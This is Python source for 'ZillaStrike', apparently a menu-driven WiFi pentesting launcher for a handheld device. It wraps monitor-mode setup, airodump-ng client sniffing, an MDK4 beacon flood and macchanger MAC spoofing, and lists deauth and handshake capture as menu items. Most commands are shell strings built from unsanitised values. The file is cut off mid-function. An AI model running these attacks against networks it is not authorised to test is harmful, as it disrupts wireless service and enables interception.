#!/usr/bin/env python3
"""ZillaStrike TUI — ZillaOS Pentesting Launcher v4.0.0
Beginner-friendly guided pentesting interface for Cardputer Zero.
"""
import curses, subprocess, os, sys, signal, time, datetime, glob, json, threading, shutil, pty, socket, tempfile, re

VERSION = "5.5.18"
HOSTNAME = "CardZilla"
LOOT_DIR = "/home/pi/loot"
LOOT_CATS = ["wifi","wifi/scans","wifi/handshakes","wifi/deauths","nmap","recon","vuln","fuzz","ble","responder","impacket","bloodhound","exploitdb","netexec","routersploit","misc"]
HISTORY_FILE = "/home/pi/.zillastrike_history.json"
WEB_PID_FILE = "/tmp/zillawebserver.pid"
# ── OTA Config ────────────────────────────────────────
OTA_REPO = "Hackazillarex/zillaos-updates"
OTA_BRANCH = "main"
OTA_RAW = f"https://raw.githubusercontent.com/{OTA_REPO}/{OTA_BRANCH}"
OTA_VERSION_URL = f"{OTA_RAW}/version.json"
OTA_ZS_URL = f"{OTA_RAW}/zillastrike.py"
OTA_FW_URL = f"{OTA_RAW}/firmware/wifi_sensing_demo.bin"
ZILLASTRIKE_PATH = "/usr/local/bin/zillastrike"
DONGLE_FW_DIR = "/usr/local/share/zillastrike/firmware"
DONGLE_FW_PATH = "/usr/local/share/zillastrike/firmware/wifi_sensing_demo.bin"

# ── Radar Config ──────────────────────────────────────
RADAR_BAR_WIDTH = 25


# ── Setup ──────────────────────────────────────────────
def ensure_loot():
    for c in LOOT_CATS:
        os.makedirs(f"{LOOT_DIR}/{c}", exist_ok=True)

def load_history():
    try:
        with open(HISTORY_FILE) as f: return json.load(f)
    except: return {"targets":[],"domains":[],"urls":[]}

def save_history(h):
    try:
        with open(HISTORY_FILE,"w") as f: json.dump(h,f)
    except: pass

def add_history(h, key, val):
    if val and val not in h.get(key,[]):
        h.setdefault(key,[]).insert(0,val)
        h[key] = h[key][:10]
        save_history(h)

def loot_path(cat, target="scan"):
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    safe = "".join(c if c.isalnum() or c in ".-_" else "_" for c in target)[:30]
    return f"{LOOT_DIR}/{cat}/{ts}_{safe}.txt"

HISTORY = load_history()
FIRSTBOOT_FLAG = "/etc/zilla-firstboot-done"

# ── Colors ─────────────────────────────────────────────
def init_colors():
    curses.start_color(); curses.use_default_colors()
    curses.init_pair(1, curses.COLOR_RED, -1)
    curses.init_pair(2, curses.COLOR_WHITE, curses.COLOR_RED)
    curses.init_pair(3, curses.COLOR_WHITE, -1)
    curses.init_pair(4, curses.COLOR_RED, -1)
    curses.init_pair(5, curses.COLOR_BLACK, curses.COLOR_RED)
    curses.init_pair(6, curses.COLOR_GREEN, -1)
    curses.init_pair(7, curses.COLOR_YELLOW, -1)

# ── UI Primitives ──────────────────────────────────────
def draw_header(stdscr, w):
    try: stdscr.addstr(0, 0, f" ZillaStrike v{VERSION} | {HOSTNAME} ".ljust(w), curses.color_pair(5)|curses.A_BOLD)
    except curses.error: pass

def draw_footer(stdscr, h, w, hint="F/X Nav  C Select  Z Back  Q Quit"):
    try: stdscr.addnstr(h-1, 0, " "*w, curses.color_pair(5)); stdscr.addnstr(h-1, 1, hint[:w-2], curses.color_pair(5))
    except curses.error: pass

def get_input(stdscr, prompt, default="", y=None, x=1):
    """Input with scrolling — supports URLs longer than screen width."""
    h, w = stdscr.getmaxyx()
    if y is None: y = h - 2
    label = f"{prompt}[{default}]: " if default else f"{prompt}: "
    max_field = w - x - 2  # leave margin
    buf = ""
    cur = 0  # cursor position in buf
    scroll = 0  # scroll offset for display

    curses.curs_set(0)
    while True:
        # Draw label + visible portion of input
        stdscr.move(y, x)
        stdscr.clrtoeol()
        # Truncate label if needed
        lab_w = min(len(label), max_field // 2)
        stdscr.addnstr(y, x, label[:lab_w], lab_w, curses.color_pair(3))
        field_start = x + lab_w
        field_w = w - field_start - 1
        if field_w < 4: field_w = 4
        # Show visible slice of buffer
        vis = buf[scroll:scroll + field_w]
        try:
            stdscr.addnstr(y, field_start, vis, field_w, curses.color_pair(6))
        except curses.error: pass
        # Position cursor
        cx = field_start + (cur - scroll)
        if 0 <= cx < w:
            try: stdscr.move(y, cx)
            except curses.error: pass
        stdscr.refresh()

        k = stdscr.getch()
        if k in (curses.KEY_ENTER, 10, 13):
            break
        elif k in (27,):  # ESC = cancel
            curses.curs_set(0)
            return default if default else ""
        elif k in (curses.KEY_BACKSPACE, 127, 8):
            if cur > 0:
                buf = buf[:cur-1] + buf[cur:]
                cur -= 1
        elif k == curses.KEY_LEFT:
            if cur > 0: cur -= 1
        elif k == curses.KEY_RIGHT:
            if cur < len(buf): cur += 1
        elif k == curses.KEY_HOME:
            cur = 0
        elif k == curses.KEY_END:
            cur = len(buf)
        elif 32 <= k <= 126:
            buf = buf[:cur] + chr(k) + buf[cur:]
            cur += 1
        # Adjust scroll to keep cursor visible
        if cur < scroll: scroll = cur
        if cur - scroll >= field_w: scroll = cur - field_w + 1

    curses.curs_set(0)
    val = buf.strip()
    return val if val else default

def confirm(stdscr, msg):
    h, w = stdscr.getmaxyx()
    stdscr.addnstr(h-2, 1, f"{msg} [y/N] ", w-2, curses.color_pair(7))
    stdscr.refresh()
    return stdscr.getch() in (ord('y'), ord('Y'))

def show_msg(stdscr, msg, color=3):
    h, w = stdscr.getmaxyx()
    stdscr.addnstr(h-2, 1, msg[:w-2], curses.color_pair(color))
    stdscr.refresh(); time.sleep(1.5)

def pick_list(stdscr, title, items, hint=None):
    """Menu picker. items = list of strings or (display, value) tuples. Returns value or None."""
    if not items: show_msg(stdscr, "Nothing found", 7); return None
    sel = 0
    while True:
        stdscr.clear(); h, w = stdscr.getmaxyx(); draw_header(stdscr, w)
        try: stdscr.addnstr(1, 1, f"-- {title} ", w-2, curses.color_pair(4)|curses.A_BOLD)
        except curses.error: pass
        vis = h - 5; start = max(0, sel - vis + 1)
        for i, idx in enumerate(range(start, min(len(items), start+vis))):
            y = i + 3
            if y >= h-1: break
            label = items[idx] if isinstance(items[idx], str) else items[idx][0]
            if idx == sel:
                try: stdscr.addnstr(y, 0, f" >>> {label}".ljust(w), curses.color_pair(2)|curses.A_BOLD)
                except curses.error: pass
            else:
                try: stdscr.addnstr(y, 3, label, curses.color_pair(3))
                except curses.error: pass
        draw_footer(stdscr, h, w, hint or "F/X Nav  C Select  Z Back")
        stdscr.refresh()
        k = stdscr.getch()
        if k in (curses.KEY_UP, ord('k'), ord('f'), ord('F')): sel = (sel-1) % len(items)
        elif k in (curses.KEY_DOWN, ord('j'), ord('x'), ord('X')): sel = (sel+1) % len(items)
        elif k in (curses.KEY_ENTER, 10, 13, ord('c'), ord('C')):
            return items[sel] if isinstance(items[sel], str) else items[sel][1]
        elif k in (27, ord('z'), ord('Z')): return None
        elif k in (ord('q'), ord('Q')): return None

# ── Run Commands ───────────────────────────────────────
def run_cmd(stdscr, cmd, cat="misc", target="scan", timeout_sec=300):
    """Run a command, auto-save output to loot, handle Ctrl+C."""
    curses.endwin()
    outfile = loot_path(cat, target)
    print(f"\n\033[1;31m[ZillaStrike]\033[0m Running: {cmd}")
    print(f"\033[1;33m[Output → {outfile}]\033[0m")
    print(f"\033[1;33m[Ctrl+C to stop]\033[0m\n")
    full_cmd = f"({cmd}) 2>&1 | tee {outfile}"
    try: subprocess.run(full_cmd, shell=True, timeout=timeout_sec)
    except subprocess.TimeoutExpired: print(f"\n\033[1;33m[Timeout {timeout_sec}s]\033[0m")
    except KeyboardInterrupt: print("\n\033[1;33m[Stopped]\033[0m")
    # Check if output file is empty
    try:
        if os.path.getsize(outfile) == 0: os.remove(outfile)
    except: pass
    print(f"\n\033[1;31m[ZillaStrike]\033[0m Press any key...")
    wait_key()
    stdscr.refresh(); curses.doupdate()

def run_cmd_quick(stdscr, cmd):
    """Run a command without saving to loot."""
    curses.endwin()
    print(f"\n\033[1;31m[ZillaStrike]\033[0m Running: {cmd}\n")
    try: subprocess.run(cmd, shell=True)
    except KeyboardInterrupt: print("\n\033[1;33m[Stopped]\033[0m")
    print(f"\n\033[1;31m[ZillaStrike]\033[0m Press any key...")
    wait_key()
    stdscr.refresh(); curses.doupdate()

def wait_key():
    try:
        import tty, termios; fd=sys.stdin.fileno(); old=termios.tcgetattr(fd)
        try: tty.setraw(fd); sys.stdin.read(1)
        finally: termios.tcsetattr(fd, termios.TCSADRAIN, old)
    except: input()

def plog(color, msg):
    """Print coloured log line (module-level helper)."""
    colors = {"red": "31", "green": "32", "blue": "34", "yellow": "33"}
    c = colors.get(color, "37")
    print(f"\033[1;{c}m{msg}\033[0m")
    sys.stdout.flush()

# ── System Detection ───────────────────────────────────
def get_wifi_ifaces():
    try:
        r = subprocess.run("ls /sys/class/net/ | while read i; do [ -d /sys/class/net/$i/wireless ] && echo $i; done",
                          shell=True, capture_output=True, text=True, timeout=5)
        ifaces = [i.strip() for i in r.stdout.strip().split('\n') if i.strip()]
        # Also check for mon interfaces (airmon-ng renames)
        r2 = subprocess.run("ls /sys/class/net/ | grep mon", shell=True, capture_output=True, text=True, timeout=5)
        mons = [i.strip() for i in r2.stdout.strip().split('\n') if i.strip()]
        # Also check for interfaces in monitor mode that lost /wireless dir
        # (some drivers like rtl8812au drop the wireless sysfs in monitor mode)
        r3 = subprocess.run("iw dev 2>/dev/null | awk '/Interface/{iface=$2} /type monitor/{print iface}'",
                          shell=True, capture_output=True, text=True, timeout=5)
        mon_ifaces = [i.strip() for i in r3.stdout.strip().split('\n') if i.strip()]
        all_ifaces = list(dict.fromkeys(ifaces + mons + mon_ifaces))  # dedupe, preserve order
        return all_ifaces if all_ifaces else ["wlan0"]
    except: return ["wlan0"]

def iface_supports_monitor(iface):
    """Check if a WiFi interface supports monitor mode (external adapters)."""
    if "mon" in iface: return True
    try:
        r = subprocess.run(f"iw phy phy$(iw dev {iface} info 2>/dev/null | grep wiphy | awk '{{print $2}}') info 2>/dev/null | grep -c monitor",
                          shell=True, capture_output=True, text=True, timeout=5)
        return int(r.stdout.strip()) > 0
    except: return False

def is_monitor_mode(iface):
    """Check if interface is currently in monitor mode (by type, not name)."""
    try:
        r = subprocess.run(f"iw dev {iface} info 2>/dev/null",
                          shell=True, capture_output=True, text=True, timeout=5)
        return "type monitor" in r.stdout
    except: return False

def find_mon_iface(ifaces):
    """Find interface currently in monitor mode. Returns (mon_iface, True) or (None, False)."""
    # First check for "mon" named interfaces (airmon-ng style)
    for i in ifaces:
        if "mon" in i:
            return i, True
    # Then check if any interface is in monitor mode without rename (rtl8812au etc)
    for i in ifaces:
        if is_monitor_mode(i):
            return i, True
    return None, False

def get_iface_driver(iface):
    """Get the driver name for a WiFi interface."""
    try:
        r = subprocess.run(f"readlink /sys/class/net/{iface}/device/driver 2>/dev/null | xargs basename",
                          shell=True, capture_output=True, text=True, timeout=5)
        return r.stdout.strip()
    except: return "unknown"

def parse_net_entry(entry):
    """Parse a scan result like 'MyWifi  ch:6  85%  AA:BB:CC:DD:EE:FF' into (ssid, channel, bssid)."""
    parts = entry.split()
    chan = ""
    bssid = ""
    ssid_parts = []
    for p in parts:
        if p.startswith("ch:"):
            chan = p[3:]
        elif ':' in p and len(p) == 17 and p.count(':') == 5:
            bssid = p
        elif p.endswith('%') and p[:-1].isdigit():
            pass  # signal — skip
        else:
            ssid_parts.append(p)
    ssid = ' '.join(ssid_parts) if ssid_parts else "unknown"
    return ssid, chan, bssid

def set_channel(mon_iface, chan):
    """Set monitor interface to target channel before attack."""
    if chan and chan.isdigit():
        # Try direct first
        r = subprocess.run(f"sudo iw dev {mon_iface} set channel {chan} 2>&1",
                          shell=True, capture_output=True, text=True, timeout=5)
        if r.returncode != 0:
            # RTL8812AU often needs down/set/up cycle
            subprocess.run(f"sudo ip link set {mon_iface} down 2>/dev/null", shell=True, timeout=5)
            subprocess.run(f"sudo iw dev {mon_iface} set channel {chan} 2>/dev/null", shell=True, timeout=5)
            subprocess.run(f"sudo ip link set {mon_iface} up 2>/dev/null", shell=True, timeout=5)

def get_my_subnet():
    try:
        # Get the actual subnet route (not 'default'), prefer lines with /
        r = subprocess.run(
            "ip route | grep -v '^default' | grep 'src' | head -1 | awk '{print $1}'",
            shell=True, capture_output=True, text=True, timeout=5)
        sub = r.stdout.strip()
        if sub and '/' in sub:
            return sub
        # Fallback: build from our IP
        ip = get_my_ip()
        if ip and ip != "check 'ip a'":
            # Assume /24
            parts = ip.split('.')
            if len(parts) == 4:
                return f"{parts[0]}.{parts[1]}.{parts[2]}.0/24"
        return "192.168.1.0/24"
    except: return "192.168.1.0/24"

def get_my_ip():
    # Try multiple methods
    for cmd in [
        "ip route get 1.1.1.1 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i==\"src\") print $(i+1)}'",
        "hostname -I 2>/dev/null | awk '{print $1}'",
        "ip -4 addr show wlan0 2>/dev/null | grep inet | awk '{print $2}' | cut -d/ -f1",
    ]:
        try:
            r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=5)
            ip = r.stdout.strip()
            if ip and ip != "unknown": return ip
        except: continue
    return "check 'ip a'"

def show_upload_wordlist(stdscr, dest_dir="/usr/share/wordlists"):
    """Show the exact SCP command to upload a custom wordlist from another machine."""
    curses.endwin()
    ip = get_my_ip()
    user = os.environ.get("USER", "pi")
    print()
    print(f"\033[1;31m  ╔═══════════════════════════════╗\033[0m")
    print(f"\033[1;31m  ║   Upload Custom Wordlist      ║\033[0m")
    print(f"\033[1;31m  ╚═══════════════════════════════╝\033[0m")
    print()
    print(f"\033[1;33m  Run this on YOUR machine:\033[0m")
    print()
    print(f"\033[1;32m  scp ~/Downloads/YOUR_WORDLIST.txt {user}@{ip}:/tmp/\033[0m")
    print()
    print(f"\033[1;33m  Then on this device (or via SSH):\033[0m")
    print()
    print(f"\033[1;32m  sudo mv /tmp/YOUR_WORDLIST.txt {dest_dir}/\033[0m")
    print()
    print(f"\033[1;36m  Replace YOUR_WORDLIST.txt with your\033[0m")
    print(f"\033[1;36m  actual filename.\033[0m")
    print()
    print(f"\033[1;33m  Destination: {dest_dir}/\033[0m")
    print()
    print("  Press any key...")
    wait_key()
    stdscr.refresh(); curses.doupdate()

def scan_networks(iface):
    """Scan WiFi networks, return list of 'SSID  ch:CH  signal%  BSSID' strings."""
    # Force rescan on the specified interface first (must be managed mode)
    scan_iface = iface if iface and not is_monitor_mode(iface) else get_scan_iface()
    try:
        subprocess.run(f"nmcli dev wifi rescan ifname {scan_iface} 2>/dev/null",
                      shell=True, timeout=10)
        time.sleep(1)
    except: pass
    # Try nmcli on that specific interface (most reliable parser) — includes channel
    try:
        r = subprocess.run(
            f"nmcli -t -f SSID,SIGNAL,BSSID,CHAN dev wifi list ifname {scan_iface} 2>/dev/null",
            shell=True, capture_output=True, text=True, timeout=20)
        if r.returncode == 0 and r.stdout.strip():
            nets = []
            seen = set()
            for line in r.stdout.strip().split('\n'):
                # nmcli -t escapes colons as \: — unescape first, then split on unescaped :
                clean = line.replace('\\:', '\x00')  # protect escaped colons
                parts = clean.split(':')
                if len(parts) >= 4:
                    ssid = parts[0].replace('\x00', ':').strip() or "(Hidden)"
                    signal = parts[1].strip()
                    bssid = ':'.join(parts[2:-1]).replace('\x00', ':').strip()
                    chan = parts[-1].strip()
                    entry = f"{ssid}  ch:{chan}  {signal}%  {bssid}"
                    if ssid not in seen:
                        seen.add(ssid)
                        nets.append(entry)
            if nets: return sorted(nets)
    except: pass

    # Fallback: iw dev scan with simple line-by-line parsing
    try:
        r = subprocess.run(
            f"sudo iw dev {iface} scan 2>/dev/null",
            shell=True, capture_output=True, text=True, timeout=30)
        nets = []
        bssid = sig = ssid = ""
        for line in r.stdout.split('\n'):
            line = line.strip()
            if line.startswith('BSS '):
                if ssid and bssid:
                    nets.append(f"{ssid}  {sig}  {bssid}")
                bssid = line.split('(')[0].replace('BSS','').strip()
                sig = ssid = ""
            elif line.startswith('signal:'):
                sig = line.split(':',1)[1].strip()
            elif line.startswith('SSID:'):
                ssid = line.split(':',1)[1].strip() or "(Hidden)"
        if ssid and bssid:
            nets.append(f"{ssid}  {sig}  {bssid}")
        seen = set()
        unique = []
        for n in nets:
            s = n.split()[0]
            if s not in seen:
                seen.add(s)
                unique.append(n)
        return sorted(unique) if unique else ["No networks found"]
    except Exception as e:
        return [f"Scan error: {e}"]

def check_monitor_rx(mon_iface, timeout_sec=5):
    """Quick check if monitor interface can receive frames (not just inject).
    Some drivers (e.g. in-kernel rtw88_8812au) can inject but not capture.
    Returns (can_rx: bool, ap_count: int)."""
    tmp_prefix = "/tmp/zs_rxcheck"
    for f in glob.glob(f"{tmp_prefix}*"):
        try: os.remove(f)
        except: pass
    try:
        subprocess.run(
            f"sudo timeout {timeout_sec} airodump-ng -w {tmp_prefix} --output-format csv {mon_iface} >/dev/null 2>&1",
            shell=True, timeout=timeout_sec + 5)
    except: pass
    ap_count = 0
    csv_files = glob.glob(f"{tmp_prefix}*.csv")
    for csv_file in csv_files:
        try:
            with open(csv_file) as f:
                for line in f:
                    if "Station MAC" in line:
                        break
                    parts = line.split(',')
                    if len(parts) >= 14:
                        mac = parts[0].strip()
                        if len(mac) == 17 and ':' in mac:
                            ap_count += 1
        except: pass
    for f in glob.glob(f"{tmp_prefix}*"):
        try: os.remove(f)
        except: pass
    return (ap_count > 0, ap_count)

def scan_clients(mon_iface, bssid, chan, timeout_sec=10):
    """Quick airodump scan to find clients connected to a BSSID. Returns list of MAC strings."""
    tmp_prefix = "/tmp/zs_clients"
    # Clean old files
    for f in glob.glob(f"{tmp_prefix}*"):
        try: os.remove(f)
        except: pass
    try:
        subprocess.run(
            f"sudo timeout {timeout_sec} airodump-ng --bssid {bssid} --channel {chan or '1'} -w {tmp_prefix} --output-format csv {mon_iface} >/dev/null 2>&1",
            shell=True, timeout=timeout_sec + 5)
    except: pass
    clients = []
    csv_files = glob.glob(f"{tmp_prefix}*.csv")
    for csv_file in csv_files:
        try:
            with open(csv_file) as f:
                in_clients = False
                for line in f:
                    if "Station MAC" in line:
                        in_clients = True
                        continue
                    if in_clients and line.strip():
                        parts = line.split(',')
                        if len(parts) >= 1:
                            mac = parts[0].strip()
                            if len(mac) == 17 and ':' in mac:
                                clients.append(mac)
        except: pass
    # Clean up
    for f in glob.glob(f"{tmp_prefix}*"):
        try: os.remove(f)
        except: pass
    return clients

# ── WiFi Attack Wizard ─────────────────────────────────
def get_scan_iface():
    """Return the best managed-mode interface for scanning (wlan0 built-in)."""
    try:
        r = subprocess.run("ls /sys/class/net/ | while read i; do [ -d /sys/class/net/$i/wireless ] && echo $i; done",
                          shell=True, capture_output=True, text=True, timeout=5)
        ifaces = [i.strip() for i in r.stdout.strip().split('\n') if i.strip()]
        # Prefer wlan0 (built-in) for scanning — it stays in managed mode
        for i in ifaces:
            if not is_monitor_mode(i) and "mon" not in i:
                return i
        return "wlan0"
    except: return "wlan0"

def get_attack_iface():
    """Return the best interface for attacks (USB adapter that supports monitor)."""
    ifaces = get_wifi_ifaces()
    # First check if something is already in monitor mode
    mon, has = find_mon_iface(ifaces)
    if mon: return mon
    # Prefer wlan1 (USB) over wlan0 (built-in)
    for i in sorted(ifaces, reverse=True):
        if "mon" not in i and iface_supports_monitor(i):
            return i
    return None

def wifi_wizard(stdscr):
    while True:
        # Detect interfaces: wlan0 for scans, wlan1 (USB) for attacks
        ifaces = get_wifi_ifaces()
        scan_if = get_scan_iface()
        atk_if = get_attack_iface()
        mon_iface, has_mon = find_mon_iface(ifaces)
        has_usb = atk_if is not None

        # Build menu
        menu = [("Scan Nearby Networks", "scan_pick"),
                ("Connect to WiFi", "wifi_connect")]
        if has_usb or has_mon:
            atk_name = mon_iface or atk_if
            menu.append(("Live Scan (airodump-ng)", "airodump"))
            if not has_mon:
                menu.append((f"Enable Monitor Mode [{atk_name}]", "mon_on"))
            else:
                menu.append((f"Disable Monitor Mode [{mon_iface}]", "mon_off"))
            menu += [
                ("Deauth Attack", "deauth_guided"),
                ("Capture Handshake", "handshake"),
                ("MDK4 Beacon Flood", "beacon"),
            ]
        else:
            menu.append(("⚠ Attacks need USB adapter", "no_mon_info"))
        menu.append(("Upload Crack Wordlist", "upload_wl"))
        menu.append(("WiFi Status / Disconnect", "wifi_status"))
        menu.append(("Change MAC Address", "mac"))

        label = f"WiFi [scan:{scan_if}"
        if has_mon: label += f" atk:{mon_iface}]"
        elif atk_if: label += f" atk:{atk_if}]"
        else: label += "]"

        action = pick_list(stdscr, label, menu)
        if not action: return

        if action == "upload_wl":
            show_upload_wordlist(stdscr, "/usr/share/wordlists")
            continue

        elif action == "no_mon_info":
            curses.endwin()
            print(f"\n\033[1;31m[ZillaStrike]\033[0m Monitor Mode Info")
            print(f"\n  Built-in WiFi ({scan_if}) = scanning only")
            print(f"  For attacks you need a USB adapter")
            print(f"  like Alfa AWUS036ACH / RTL8812AU.")
            print(f"\n  Plug in USB WiFi and re-open this menu.\n")
            print(f"\033[1;31m[ZillaStrike]\033[0m Press any key...")
            wait_key()
            stdscr.refresh(); curses.doupdate()
        elif action == "mon_on":
            target_if = atk_if or "wlan1"
            driver = get_iface_driver(target_if)
            curses.endwin()
            print(f"\n\033[1;31m[ZillaStrike]\033[0m Enabling monitor on {target_if}...")
            # Disconnect interface from WiFi and tell NM to leave it alone
            subprocess.run(f"sudo nmcli dev disconnect {target_if} 2>/dev/null", shell=True, timeout=5)
            subprocess.run(f"sudo nmcli dev set {target_if} managed no 2>/dev/null", shell=True, timeout=5)
            # Wait for NM to fully release the interface
            for _w in range(10):
                r_nm = subprocess.run(f"nmcli -t -f DEVICE,STATE dev status 2>/dev/null | grep '^{target_if}:'",
                    shell=True, capture_output=True, text=True, timeout=5)
                if "connected" not in r_nm.stdout.lower():
                    break
                time.sleep(0.5)
            else:
                print(f"  \033[1;33m[Warning] NM slow to release {target_if}\033[0m")
            # Full driver reset + airmon-ng start for proper RX support.
            # rtw88_8812au needs module reload to clear stale monitor state,
            # then airmon-ng start (NOT check kill!) for monitor with RX.
            if driver and "rtw88" in driver:
                print(f"  Resetting {driver} driver...")
                subprocess.run(f"sudo ip link set {target_if} down 2>/dev/null", shell=True, timeout=5)
                subprocess.run(f"sudo modprobe -r {driver} 2>/dev/null", shell=True, timeout=10)
                time.sleep(2)
                subprocess.run(f"sudo modprobe {driver} 2>/dev/null", shell=True, timeout=10)
                for _w2 in range(10):
                    r_if = subprocess.run(f"ip link show {target_if} 2>/dev/null",
                        shell=True, capture_output=True, text=True, timeout=5)
                    if r_if.returncode == 0:
                        break
                    time.sleep(1)
                else:
                    print(f"  \033[1;33m[Warning] {target_if} slow to reappear\033[0m")
            subprocess.run(f"sudo airmon-ng start {target_if} 2>&1", shell=True, timeout=15)
            time.sleep(1)
            # Check if airmon-ng created a separate mon interface (e.g. wlan1mon)
            new_ifaces = get_wifi_ifaces()
            mon_found, _ = find_mon_iface(new_ifaces)
            if mon_found or is_monitor_mode(target_if):
                actual = mon_found or target_if
                print(f"\n\033[1;32m[OK] Monitor mode on {actual}\033[0m")
                print(f"\033[1;32m[OK] {scan_if} still available for scanning\033[0m")
            else:
                # Fallback: try iw method
                print(f"\033[1;33m[airmon-ng didn't take, trying iw...]\033[0m")
                subprocess.run(f"sudo ip link set {target_if} down 2>&1", shell=True, timeout=5)
                time.sleep(0.3)
                subprocess.run(f"sudo iw dev {target_if} set type monitor 2>&1", shell=True, timeout=5)
                subprocess.run(f"sudo ip link set {target_if} up 2>&1", shell=True, timeout=5)
                time.sleep(0.5)
                if is_monitor_mode(target_if):
                    print(f"\n\033[1;32m[OK] Monitor mode on {target_if}\033[0m")
                else:
                    print(f"\n\033[1;31m[FAIL] Could not enable monitor mode\033[0m")
                    print(f"  Interface: {target_if}  Driver: {driver}")
            print(f"\n\033[1;31m[ZillaStrike]\033[0m Press any key...")
            wait_key()
            stdscr.refresh(); curses.doupdate()
        elif action == "mon_off":
            if mon_iface and is_monitor_mode(mon_iface):
                # airmon-ng stop + driver reload for clean state
                drv = get_iface_driver(mon_iface)
                run_cmd_quick(stdscr, f"sudo timeout 10 airmon-ng stop {mon_iface} 2>/dev/null; sudo ip link set {mon_iface} down 2>/dev/null && sudo iw dev {mon_iface} set type managed 2>/dev/null && sudo ip link set {mon_iface} up 2>/dev/null; sudo nmcli dev set {mon_iface} managed yes 2>/dev/null")
                # Reload driver to fully clear stale monitor state
                if drv and "rtw88" in drv:
                    subprocess.run(f"sudo modprobe -r {drv} 2>/dev/null", shell=True, timeout=10)
                    time.sleep(2)
                    subprocess.run(f"sudo modprobe {drv} 2>/dev/null", shell=True, timeout=10)
                    time.sleep(3)
                    subprocess.run(f"sudo nmcli dev set {mon_iface} managed yes 2>/dev/null", shell=True, timeout=5)
        elif action == "wifi_status":
            curses.endwin()
            print(f"\n\033[1;31m[ZillaStrike]\033[0m WiFi Status\n")
            r = subprocess.run(f"nmcli -t -f NAME,DEVICE,TYPE con show --active 2>/dev/null",
                shell=True, capture_output=True, text=True, timeout=5)
            wifi_conn = None
            for line in r.stdout.strip().split('\n'):
                if 'wireless' in line or 'wifi' in line:
                    parts = line.replace('\\:', '\x00').split(':')
                    wifi_conn = parts[0].replace('\x00', ':')
            if wifi_conn:
                subprocess.run(f"nmcli dev show {scan_if} 2>/dev/null | grep -E 'CONNECTION|IP4.ADDRESS|IP4.GATEWAY|IP4.DNS|GENERAL.STATE'",
                    shell=True, timeout=5)
                print(f"\n  \033[1;33mDisconnect?\033[0m (y/n) ", end="", flush=True)
                ch = sys.stdin.read(1) if sys.stdin.readable() else 'n'
                if ch.lower() == 'y':
                    subprocess.run(f"nmcli dev disconnect {scan_if} 2>/dev/null", shell=True, timeout=5)
                    # Clean up zilla-wifi profile if it exists
                    subprocess.run(["nmcli", "con", "delete", "zilla-wifi"],
                        capture_output=True, timeout=5)
                    print(f"\n\033[1;32m[Disconnected]\033[0m")
            else:
                print(f"  Not connected to any WiFi network")
                print(f"  Interface: {scan_if}")
                # Show saved connections
                r2 = subprocess.run("nmcli -t -f NAME,TYPE con show 2>/dev/null | grep wireless",
                    shell=True, capture_output=True, text=True, timeout=5)
                if r2.stdout.strip():
                    print(f"\n  Saved networks:")
                    for line in r2.stdout.strip().split('\n'):
                        name = line.replace('\\:', '\x00').split(':')[0].replace('\x00', ':')
                        print(f"    - {name}")
                    print(f"\n  Reconnect with: WiFi > Connect to WiFi")
            print(f"\nPress any key...")
            wait_key()
            stdscr.refresh(); curses.doupdate()
        elif action == "mac":
            mac_if = pick_list(stdscr, "Change MAC on", [(i, i) for i in ifaces if "mon" not in i])
            if mac_if:
                run_cmd_quick(stdscr, f"sudo ifconfig {mac_if} down && sudo macchanger -r {mac_if} && sudo ifconfig {mac_if} up")
        elif action == "airodump":
            _ifaces = get_wifi_ifaces(); _mon, _has_mon = find_mon_iface(_ifaces)
            if not _has_mon:
                show_msg(stdscr, "Enable Monitor Mode first!", 7)
                continue
            run_cmd(stdscr, f"sudo timeout 30 airodump-ng {_mon}", "wifi/scans", f"scan_{_mon}", 35)
        elif action == "beacon":
            _ifaces = get_wifi_ifaces(); _mon, _has_mon = find_mon_iface(_ifaces)
            if not _has_mon:
                show_msg(stdscr, "Enable Monitor Mode first!", 7)
                continue
            run_cmd(stdscr, f"sudo timeout 30 mdk4 {_mon} b -c 1", "wifi/deauths", "beacon_flood", 35)
        elif action == "wifi_connect":
            show_msg(stdscr, f"Scanning on {scan_if}...", 7)
            nets = scan_networks(scan_if)
            if not nets or nets[0].startswith("No net") or nets[0].startswith("Scan error"):
                show_msg(stdscr, nets[0] if nets else "No networks found", 7)
                continue
            target = pick_list(stdscr, "Connect to Network", nets)
            if not target: continue
            ssid, chan, bssid = parse_net_entry(target)
            # Ask if open or secured
            sec_type = pick_list(stdscr, f"{ssid}", [
                ("WPA/WPA2 (password)", "wpa"),
                ("Open (no password)", "open"),
            ])
            if not sec_type: continue
            pw = None
            if sec_type == "wpa":
                pw = get_input(stdscr, f"Password for {ssid}")
                if pw is None: continue
            curses.endwin()
            print(f"\n\033[1;31m[ZillaStrike]\033[0m Connecting to {ssid}...")
            # Force NM rescan
            subprocess.run(f"nmcli dev wifi rescan ifname {scan_if} 2>/dev/null",
                          shell=True, timeout=10)
            time.sleep(2)
            # Remove any old zilla-wifi profile before creating new one
            subprocess.run(["nmcli", "con", "delete", "zilla-wifi"], capture_output=True, timeout=5)
            time.sleep(0.5)
            # Two-step method: create connection profile then activate
            # NOTE: do NOT disconnect wlan0 here — it kills the interface and
            # nmcli can't find any networks.  Let nmcli handle the switchover.
            add_cmd = ["nmcli", "con", "add", "type", "wifi", "con-name", "zilla-wifi",
                       "ssid", ssid, "ifname", scan_if]
            if pw:
                add_cmd += ["wifi-sec.key-mgmt", "wpa-psk", "wifi-sec.psk", pw]
            r = subprocess.run(add_cmd, capture_output=True, text=True, timeout=15)
            if r.returncode != 0:
                err = r.stderr.strip() or r.stdout.strip() or "Failed to create profile"
                print(f"\n\033[1;31m[FAILED]\033[0m {err}")
            else:
                print(f"  Profile created, activating...")
                r2 = subprocess.run(["nmcli", "con", "up", "zilla-wifi"],
                    capture_output=True, text=True, timeout=30)
                if r2.returncode == 0:
                    time.sleep(2)
                    ip_r = subprocess.run(f"ip -4 addr show {scan_if} | grep inet",
                        shell=True, capture_output=True, text=True, timeout=5)
                    ip_addr = ip_r.stdout.strip().split()[1].split('/')[0] if ip_r.stdout.strip() else "pending..."
                    print(f"\n\033[1;32m[CONNECTED]\033[0m {ssid}")
                    print(f"  Interface: {scan_if}")
                    print(f"  IP: {ip_addr}")
                else:
                    err = r2.stderr.strip() or r2.stdout.strip() or "Activation failed"
                    print(f"\n\033[1;31m[FAILED]\033[0m {err}")
                    # Clean up failed profile
                    subprocess.run(["nmcli", "con", "delete", "zilla-wifi"], capture_output=True, timeout=5)
            print(f"\nPress any key...")
            wait_key()
